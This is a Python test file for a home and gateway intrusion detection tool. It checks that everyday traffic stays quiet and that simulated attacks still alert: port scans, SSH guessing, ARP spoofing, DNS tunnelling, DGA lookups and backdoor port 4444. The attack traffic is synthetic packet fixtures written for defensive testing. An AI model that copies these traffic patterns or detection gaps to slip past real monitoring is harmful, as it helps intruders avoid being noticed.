    def test_a_dns_answer_to_this_pcs_own_port_65535(self):
        """A HIGH "Connection to known bad port 65535": a resolver answering the
        port this PC asked from, which Windows picks from 49152 to 65535."""
        ids, alerts = ping_engine()
        for p in captured(udp_roles(), udp(PC, 65535, '198.51.100.53', 53),
                          udp('198.51.100.53', 53, PC, 65535, ts=T0 + 0.02)):
            ids.inspect_packet(p)
        self.assertNotIn('BAD-PORT', [a.rule_id for a in alerts])

    def test_the_ipv6_router_answering_for_itself_and_failing_over(self):
        """Its own advertisements, its VRRP address's, and one stale answer
        from a device that once held the address."""
        ids, alerts = _Lan(self).engine()
        ids.inspect_packet(arp(GATEWAY, GW_MAC, target=PC, ts=T0))
        ids.inspect_packet(v6.advert('fe80::1', GW_MAC, ts=T0 + 1))
        for i in range(5):
            ids.inspect_packet(neighbor_advert('fe80::1', GW_MAC, ts=T0 + 10 + i))
            ids.inspect_packet(neighbor_advert('fe80::1', '00:00:5e:00:02:01', ts=T0 + 20 + i))
        ids.inspect_packet(neighbor_advert('fe80::1', '00:00:5e:00:53:44', ts=T0 + 40))
        self.assertEqual([a.rule_id for a in alerts if a.rule_id.startswith('NDP')], [])

    def test_the_gateway_refreshing_its_neighbor_table(self):
        """A router asks ARP for every address it routes to, its DHCP pool's
        empty ones too, round after round."""
        ids, alerts, t = listened(_Lan(self))
        for rnd in range(3):
            for i in range(2, 255):
                ids.inspect_packet(who_has(GATEWAY, GW_MAC, f'192.168.10.{i}',
                                           t + rnd * 30 + i * 0.01))
        self.assertNotIn('ARP-SWEEP', [a.rule_id for a in alerts])

    def test_home_assistant_restarting_and_polling_its_devices(self):
        """Its ARP cache empty, it asks for forty devices at once, and for a
        few unplugged since."""
        ids, alerts, t = listened(_Lan(self))
        gone = [f'192.168.10.{i}' for i in range(200, 211)]
        for i, ip in enumerate(TALKING + gone):
            ids.inspect_packet(who_has(HA, '00:00:5e:00:53:97', ip, t + i * 0.05))
        self.assertNotIn('ARP-SWEEP', [a.rule_id for a in alerts])

    def test_home_assistant_polling_its_plugs_all_day(self):
        """Forty plugs on port 80 every 30 seconds, and eleven it still has
        that were unplugged."""
        ids, alerts, t = listened(_Lan(self))
        gone = [f'192.168.10.{i}' for i in range(200, 211)]
        for rnd in range(20):
            for i, ip in enumerate(TALKING + gone):
                ids.inspect_packet(syn(HA, ip, 80, t + rnd * 30 + i * 0.05, sport=41000 + i))
        self.assertNotIn('PORT-SWEEP', [a.rule_id for a in alerts])

    def test_this_pcs_own_network_audit(self):
        """The audit's ARP sweep of the /24 and its connects to each port,
        from this PC while it runs."""
        from unittest import mock
        ids, alerts, t = listened(_Lan(self))
        with mock.patch('src.audit.is_running', return_value=True):
            for i in range(2, 255):
                ids.inspect_packet(who_has(PC, '00:00:5e:00:53:32', f'192.168.10.{i}',
                                           t + i * 0.01))
            for port in (22, 80, 443, 8080):
                for i in range(2, 255):
                    ids.inspect_packet(syn(PC, f'192.168.10.{i}', port, t + 5 + i * 0.01))
        self.assertEqual([a.rule_id for a in alerts if a.rule_id.endswith('-SWEEP')], [])

    def test_a_client_retrying_a_file_server_that_is_stopped(self):
        """A HIGH "Potential Brute Force (SMB)": four tries in thirty seconds,
        each SYN and its two repeats refused with a reset."""
        ids, alerts = defects.engine()
        for attempt in range(4):
            for retry in range(3):
                for p in defects.connection(PC, 50000 + attempt, NAS, 445,
                                            T0 + attempt * 7 + retry * 0.5, accepted=False):
                    ids.inspect_packet(p)
        self.assertNotIn('BRUTE-FORCE', [a.rule_id for a in alerts])

    def test_database_connections_opened_together_and_kept(self):
        """Logins are counted by connections now: twelve opened in a second by
        one program and used for an hour are not attempts."""
        ids, alerts = defects.engine()
        for i in range(12):
            for p in defects.connection(PC, 50000 + i, NAS, 5432, T0 + i * 0.05)[:5]:
                ids.inspect_packet(p)
        for i in range(12):
            ids.inspect_packet(tcp(PC, 50000 + i, NAS, 5432, flags='FA', server=5432,
                                   ts=T0 + 3600 + i))
        self.assertNotIn('BRUTE-FORCE', [a.rule_id for a in alerts])

    def test_a_web_application_connecting_to_its_database_for_every_request(self):
        """Ten requests a second, each on its own connection: every one was a
        short connection to PostgreSQL, and ten in thirty seconds a HIGH."""
        raised = logins.run(logins.pg_request(logins.WEB, 30000 + i, T0 + i * 0.1)
                            for i in range(600))
        self.assertNotIn('BRUTE-FORCE', [a.rule_id for a in raised])

    def test_a_scripted_ssh_loop_that_succeeds(self):
        """A deployment script running a command over ssh once a second."""
        raised = logins.run(logins.ssh_command(PC, 50000 + i, NAS, T0 + i) for i in range(300))
        self.assertNotIn('BRUTE-FORCE', [a.rule_id for a in raised])

    def test_an_smb_client_reconnecting(self):
        """A file browser whose connection to the NAS drops and comes back."""
        raised = logins.run(logins.smb_session(PC, 50000 + i, T0 + i * 2) for i in range(120))
        self.assertNotIn('BRUTE-FORCE', [a.rule_id for a in raised])

    def test_ssh_sessions_one_after_another_through_an_hour(self):
        """A short session every ten seconds: three in any thirty."""
        ids, alerts = defects.engine()
        for i in range(360):
            for p in defects.connection(PC, 50000 + i, NAS, 22, T0 + i * 10):
                ids.inspect_packet(p)
        self.assertNotIn('BRUTE-FORCE', [a.rule_id for a in alerts])

    def test_a_household_on_the_nas(self):
        """SYNs to one server are counted from all its clients now: sixty of
        them opening a connection a second each, for a minute, are a busy day."""
        ids, alerts = defects.engine(defects.environment())
        for i in range(3600):
            ids.inspect_packet(defects.syn(f'192.168.10.{100 + i % 60}', NAS, T0 + i / 60,
                                           port=(445, 5000)[i % 2], sport=40000 + i % 20000))
        self.assertEqual([a.rule_id for a in alerts if a.rule_id.startswith('SYN-FLOOD')], [])

    def test_a_vpn_reaching_twenty_peers_behind_one_nat(self):
        """The nine HIGH "Port Scan Detected" of the third review, with more
        peers: scans of high ports alert now, and this must not be one."""
        ids, alerts = defects.engine()
        ports = [3306, 3389, 8080] + [20011 + i * 1777 for i in range(17)]
        for i, port in enumerate(ports):
            ids.inspect_packet(udp(PC, 41641, '45.60.10.114', port, ts=T0 + i))
        for port in (53, 123, 1900, 5351):
            ids.inspect_packet(udp(PC, 50000 + port, GATEWAY, port, ts=T0 + 30))
        self.assertNotIn('PORT-SCAN', [a.rule_id for a in alerts])

    def test_a_server_answering_its_client_on_many_ports(self):
        """Home Assistant answering forty connections from this PC, seen with
        their handshakes and joined mid-way."""
        for server in (8123, 0):
            ids, alerts = defects.engine()
            for i in range(40):
                for flags in ('SA', 'PA'):
                    ids.inspect_packet(tcp(HA, 8123, PC, 1024 + i * 331, flags=flags,
                                           server=server, ts=T0 + i))
            self.assertNotIn('PORT-SCAN', [a.rule_id for a in alerts])

    def test_a_page_of_services_on_one_server(self):
        """Ten connections to ten services on one host, and a minute of the
        usual traffic elsewhere."""
        ids, alerts = defects.engine()
        for i, port in enumerate((3000, 5000, 7878, 8080, 8096, 8123, 8989, 9000, 19999,
                                  32400)):
            ids.inspect_packet(tcp(PC, 50000 + i, NAS, port, flags='S', server=port, ts=T0 + i))
        for port in (80, 443, 853, 993, 5228):
            ids.inspect_packet(tcp(PC, 51000 + port, '45.60.10.114', port, flags='S',
                                   server=port, ts=T0 + 20))
        for port in (53, 123):
            ids.inspect_packet(udp(PC, 52000 + port, GATEWAY, port, ts=T0 + 21))
        self.assertNotIn('PORT-SCAN', [a.rule_id for a in alerts])

    def test_discovery_and_its_ports_on_the_local_network(self):
        """What the noise skip is for, through the real one: ten minutes of
        name, service and address discovery, neighbor discovery, and the UniFi
        console and a Chromecast on their own ports."""
        ids, alerts = defects.engine(defects.environment())
        pc6, router6, cast, console = 'fe80::32', 'fe80::1', '192.168.10.54', '192.168.10.7'
        for i in range(600):
            ts, port = T0 + i, 50000 + i
            for p in (
                    udp(pc6, 5353, 'ff02::fb', 5353, ts=ts),
                    udp(PC, 5353, '224.0.0.251', 5353, ts=ts),
                    udp(f'fe80::{2 + i % 30:x}', 5353, pc6, 5353, ts=ts),
                    udp(PC, port, '239.255.255.250', 1900, ts=ts),
                    udp(pc6, port, 'ff02::1:3', 5355, ts=ts),
                    udp(PC, 137, '192.168.10.255', 137, ts=ts),
                    udp(PC, 138, '192.168.10.255', 138, ts=ts),
                    udp('0.0.0.0', 68, '255.255.255.255', 67, ts=ts),
                    udp(pc6, 546, 'ff02::1:2', 547, ts=ts),
                    udp(router6, 547, pc6, 546, ts=ts),
                    udp(console, 40000 + i, '255.255.255.255', 10001, ts=ts),
                    tcp(PC, port, console, 8443, flags='S', server=8443, ts=ts),
                    tcp(PC, port, cast, 8008, flags='S', server=8008, ts=ts),
                    tcp(PC, port, NAS, 139, flags='S', server=139, ts=ts),
                    defects.echo(pc6, f'fe80::{2 + i % 30:x}', ts, icmp_type=135),
                    defects.echo(f'fe80::{2 + i % 30:x}', pc6, ts, icmp_type=136),
                    defects.echo(router6, 'ff02::1', ts, icmp_type=134)):
                ids.inspect_packet(p)
        self.assertEqual([a.rule_id for a in alerts], [])

    def test_a_page_load_through_the_routers_link_local_address(self):
        """A router that hands out its fe80:: address as the resolver. Its
        lookups are inspected now, and 80 in eight seconds are a web page."""
        ids, alerts = defects.engine(defects.environment())
        for i in range(80):
            ids.inspect_packet(udp('fe80::32', 50000 + i, 'fe80::1', 53, ts=T0 + i * 0.1,
                                   dns_query=f'cdn{i}.example.com'))
        self.assertEqual([a.rule_id for a in alerts], [])

    def test_a_pooled_redis_connection_open_before_capture_started(self):
        """Found by the whole-program review: a connection that authenticated
        before NetSentinel started (every pooled one, at each start) was a
        CRITICAL "Redis No Auth"."""
        get = b'*2\r\n$3\r\nGET\r\n$3\r\nkey\r\n'
        raised = _Pipeline().feed(tcp(PC, 50000, NAS, 6379, get, server=6379),
                                  tcp(NAS, 6379, PC, 50000, b'$5\r\nvalue\r\n', server=6379,
                                      ts=T0 + 0.01))
        self.assertNotIn('Redis No Auth', ' '.join(a.title for a in raised))

    def test_home_assistants_token_on_four_days(self):
        """Four CRITICAL alerts for one standing condition; now one, at HIGH."""
        from src.exposures import ExposureRegistry
        path = os.path.join(tempfile.mkdtemp(prefix='ns_corpus_'), 'exposures.json')
        raised = []
        for _ in range(4):                  # four runs of NetSentinel, one a day
            registry = ExposureRegistry()
            registry.attach(path)
            pipeline = _Pipeline(registry=registry)
            raised += pipeline.feed(ha_token_request())
            registry.save(force=True)
        self.assertEqual([sev(a) for a in raised], ['HIGH'])

    def test_reading_the_vendors_website(self):
        """Reading about a tool is not running it."""
        from src.remote_services import RemoteServiceWatch
        watch = RemoteServiceWatch(learning=lambda: False)
        alerts = []
        for name in ('anydesk.com', 'www.anydesk.com', 'support.teamviewer.com',
                     'www.rustdesk.com', 'docs.ngrok.io'):
            alerts += watch.observe(tls_hello(name, src=PC))
            alerts += watch.observe(lookup_of(name, src=PC))
        self.assertEqual(alerts, [])

    def test_a_tool_already_in_use_during_learning(self):
        """The help desk's ScreenConnect, there before NetSentinel was, and
        still there after a restart."""
        from src.remote_services import RemoteServiceWatch
        path = os.path.join(tempfile.mkdtemp(prefix='ns_corpus_'), 'remote_services.json')
        self.addCleanup(shutil.rmtree, os.path.dirname(path), True)
        learning = RemoteServiceWatch(learning=lambda: True, path=path)
        alerts = learning.observe(tls_hello('instance-7.relay.screenconnect.com', src=PC))
        learning.write()
        after = RemoteServiceWatch(learning=lambda: False, path=path)
        for day in range(3):
            alerts += after.observe(tls_hello('instance-7.relay.screenconnect.com', src=PC,
                                              ts=T0 + day * DAY))
        self.assertEqual(alerts, [])


# ═══════════════════════════════════════════════════════════════════════════
#  Network sensor mode: the first five hours on a mirror port of a gateway's
#  uplink (sensor.mode "network", src/sensor.py). Every alert goes through the
#  verifier, which may raise or lower it, as in the app.
# ═══════════════════════════════════════════════════════════════════════════

def verified(alerts):
    from src.alert_verify import AlertVerifier
    verifier = AlertVerifier(reset_config())
    for alert in alerts:
        verifier.verify_alert(alert)
    return alerts


class TestAttacksStillAlertOnAMirror(unittest.TestCase):

    assertRaised = TestAttacksStillAlert.assertRaised

    def test_a_port_scan_of_a_server(self):
        sensor = mirror.Sensor(self)
        for i in range(20):
            sensor.feed(mirror.tcp(mirror.PHONE, 40000 + i, mirror.SERVER, 20 + i * 7, 'S',
                                   ts=T0 + i))
        self.assertRaised(verified(sensor.alerts), 'PORT-SCAN', 'MEDIUM')

    def test_password_guessing_against_a_server(self):
        """Seen from the mirror, the alert reads from the client whichever end
        closed the connection."""
        sensor = mirror.Sensor(self)
        for i in range(40):
            ts, port = T0 + i * 0.7, 40000 + i
            sensor.feed(mirror.tcp(mirror.PHONE, port, mirror.SERVER, 22, 'S', ts=ts),
                        mirror.tcp(mirror.SERVER, 22, mirror.PHONE, port, 'SA', ts=ts + 0.01),
                        mirror.tcp(mirror.PHONE, port, mirror.SERVER, 22, 'PA', 600, ts=ts + 0.1),
                        mirror.tcp(mirror.SERVER, 22, mirror.PHONE, port, 'FA', ts=ts + 0.5),
                        mirror.tcp(mirror.PHONE, port, mirror.SERVER, 22, 'FA', ts=ts + 0.51))
        [alert] = self.assertRaised(verified(sensor.alerts), 'BRUTE-FORCE', 'HIGH')
        self.assertEqual((alert.src_ip, alert.dst_ip, alert.dst_port),
                         (mirror.PHONE, mirror.SERVER, 22))

    def test_poisoning_the_networks_arp(self):
        sensor = mirror.Sensor(self)
        sensor.feed(mirror.arp(mirror.ROUTER_A, mirror.ROUTER_MAC, '10.1.0.50'))
        for n in range(9):
            sensor.feed(mirror.arp(f'10.1.0.{100 + n}', mirror.EVIL_MAC, mirror.ROUTER_A,
                                   ts=T0 + 1 + n))
        self.assertRaised(verified(sensor.alerts), 'ARP-MAC-MULTI-IP', 'HIGH')

    def test_impersonating_the_router_on_another_network(self):
        sensor = mirror.Sensor(self, router_macs=[mirror.ROUTER_MAC])
        sensor.feed(mirror.arp(mirror.ROUTER_B, mirror.ROUTER_MAC, mirror.AP1))
        sensor.feed(mirror.arp(mirror.ROUTER_B, mirror.EVIL_MAC, mirror.AP1, ts=T0 + 5))
        self.assertRaised(verified(sensor.alerts), 'ARP-SPOOF', 'CRITICAL')

    def test_a_dns_tunnel_from_a_device(self):
        sensor = mirror.Sensor(self)
        sensor.feed(*(mirror.lookup(mirror.PHONE, mirror.ROUTER_A,
                                    f'{encoded(40, i)}.t.tunnel-domain.example', T0 + i,
                                    port=40000 + i) for i in range(5)))
        self.assertRaised(verified(sensor.alerts), 'DNS-TUNNEL', 'HIGH')

    def test_a_dns_tunnel_from_a_device_posing_as_a_resolver(self):
        """Answers sent to three devices unasked do not make it a resolver,
        whose own lookups would not be judged."""
        sensor = mirror.Sensor(self)
        for i in range(3):
            sensor.feed(mirror.udp(mirror.PHONE, 53, f'10.1.0.{20 + i}', 50000 + i,
                                   ts=T0 + i, dns_query='example.com', dns_rcode=0,
                                   dns_answers=('192.0.2.1',)))
        sensor.feed(*(mirror.lookup(mirror.PHONE, mirror.ROUTER_A,
                                    f'{encoded(40, i)}.t.tunnel-domain.example', T0 + 10 + i,
                                    port=40000 + i) for i in range(5)))
        self.assertRaised(verified(sensor.alerts), 'DNS-TUNNEL', 'HIGH')

    def test_a_dga_burst_from_a_device(self):
        sensor = mirror.Sensor(self, router_ips=[mirror.ROUTER_A])
        for i, label in enumerate(mirror.DGA):
            sensor.feed(mirror.failed_lookup(mirror.ROUTER_A, mirror.PHONE, f'{label}.com',
                                             T0 + i))
        self.assertRaised(verified(sensor.alerts), 'DNS-NXDOMAIN-BURST', 'MEDIUM')

    def test_a_session_from_a_listed_attacker(self):
        sensor = mirror.Sensor(self, threat_intel=mirror.Intel())
        mirror.connect_in(sensor, data=True)
        self.assertRaised(verified(sensor.alerts), 'THREAT-INTEL-IP', 'HIGH')

    def test_a_device_calling_a_listed_address(self):
        sensor = mirror.Sensor(self, threat_intel=mirror.Intel())
        sensor.feed(mirror.tcp(mirror.PHONE, 50123, mirror.ATTACKER, 8443, 'S'))
        self.assertRaised(verified(sensor.alerts), 'THREAT-INTEL-IP', 'HIGH')

    def test_a_listed_address_reaching_a_service_not_published(self):
        sensor = mirror.Sensor(self, threat_intel=mirror.Intel(),
                               published_services=[mirror.SERVER + ':443'])
        mirror.connect_in(sensor, port=3389)
        self.assertRaised(verified(sensor.alerts), 'THREAT-INTEL-IP', 'HIGH')

    def test_a_listed_address_probing_is_still_noted(self):
        sensor = mirror.Sensor(self, threat_intel=mirror.Intel())
        mirror.connect_in(sensor)
        self.assertRaised(verified(sensor.alerts), 'THREAT-INTEL-INBOUND', 'LOW')

    def test_a_backdoor_port_to_the_internet(self):
        sensor = mirror.Sensor(self)
        sensor.feed(mirror.tcp(mirror.PHONE, 50000, mirror.ATTACKER, 4444, 'S'))
        self.assertRaised(verified(sensor.alerts), 'BAD-PORT', 'HIGH')


class TestFalseAlarmsStayQuietOnAMirror(unittest.TestCase):

    def assertQuiet(self, alerts, rule, above='LOW'):
        loud = [a for a in verified(alerts) if a.rule_id == rule and _RANK[sev(a)] > _RANK[above]]
        self.assertEqual(loud, [], f'{rule} raised above {above}')

    def test_access_points_answering_their_console(self):
        """43 HIGH "Port Scan Detected" in five hours."""
        sensor = mirror.Sensor(self)
        mirror.controller_checks(sensor, mirror.AP1, T0)
        mirror.controller_checks(sensor, mirror.AP2, T0 + 1)
        self.assertNotIn('PORT-SCAN', sensor.rules())

    def test_the_router_answering_arp_on_every_network(self):
        """12 HIGH "One MAC Claiming Many IP Addresses": the gateway's MAC."""
        sensor = mirror.Sensor(self)
        sensor.feed(mirror.arp(mirror.ROUTER_A, mirror.ROUTER_MAC, '10.1.0.50'))
        for n in range(9):
            sensor.feed(mirror.arp(f'10.{n + 1}.0.1', mirror.ROUTER_MAC, f'10.{n + 1}.0.50',
                                   ts=T0 + 1 + n))
        self.assertNotIn('ARP-MAC-MULTI-IP', sensor.rules())

    def test_listed_scanners_probing_the_published_server(self):
        """56 HIGH "Known Malicious IP", replies from the server among them."""
        sensor = mirror.Sensor(self, threat_intel=mirror.Intel())
        for i in range(5):
            mirror.connect_in(sensor, sport=41000 + i, ts=T0 + i * 60)
        sensor.feed(mirror.tcp(mirror.SERVER, 443, mirror.SCANNER, 56186, 'FA'),
                    mirror.tcp(mirror.CONTAINER, 25565, mirror.ATTACKER, 35446, 'FA'))
        self.assertQuiet(sensor.alerts, 'THREAT-INTEL-INBOUND')
        self.assertNotIn('THREAT-INTEL-IP', sensor.rules())

    def test_a_camera_and_its_recorder_on_6666(self):
        """102 HIGH "Known Malicious Port (IRC backdoors)"."""
        sensor = mirror.Sensor(self)
        for i in range(10):
            sensor.feed(mirror.tcp(mirror.CAMERA, 50000 + i, mirror.RECORDER, 6666, 'S',
                                   ts=T0 + i * 60))
        self.assertQuiet(sensor.alerts, 'BAD-PORT')
        self.assertEqual(len(sensor.raised('BAD-PORT')), 1)

    def test_one_long_name_from_a_phone_and_a_tv(self):
        sensor = mirror.Sensor(self)
        sensor.feed(mirror.lookup(mirror.PHONE, mirror.ROUTER_A,
                                  f'{encoded(40)}.g.aa.fraud-check.example', T0),
                    mirror.lookup(mirror.TV, mirror.ROUTER_A,
                                  f'{encoded(40, 2)}.prod.voice.example', T0 + 1))
        self.assertNotIn('DNS-TUNNEL', sensor.rules())

    def test_a_resolver_forwarding_its_clients_failed_lookups(self):
        sensor = mirror.Sensor(self, dns_servers=['10.1.0.5'])
        for i, label in enumerate(mirror.DGA):
            sensor.feed(mirror.failed_lookup('9.9.9.9', '10.1.0.5', f'{label}.com', T0 + i))
        self.assertNotIn('DNS-NXDOMAIN-BURST', sensor.rules())

    def test_a_page_load_through_the_router(self):
        """Two "Excessive DNS Queries": 51 lookups in 10 s to the router."""
        sensor = mirror.Sensor(self, router_ips=[mirror.ROUTER_A])
        for i in range(60):
            sensor.feed(mirror.lookup(mirror.PHONE, mirror.ROUTER_A, f'cdn{i}.example.com',
                                      T0 + i * 0.1, port=40000 + i))
        self.assertNotIn('DNS-FLOOD', sensor.rules())


if __name__ == '__main__':
    unittest.main()
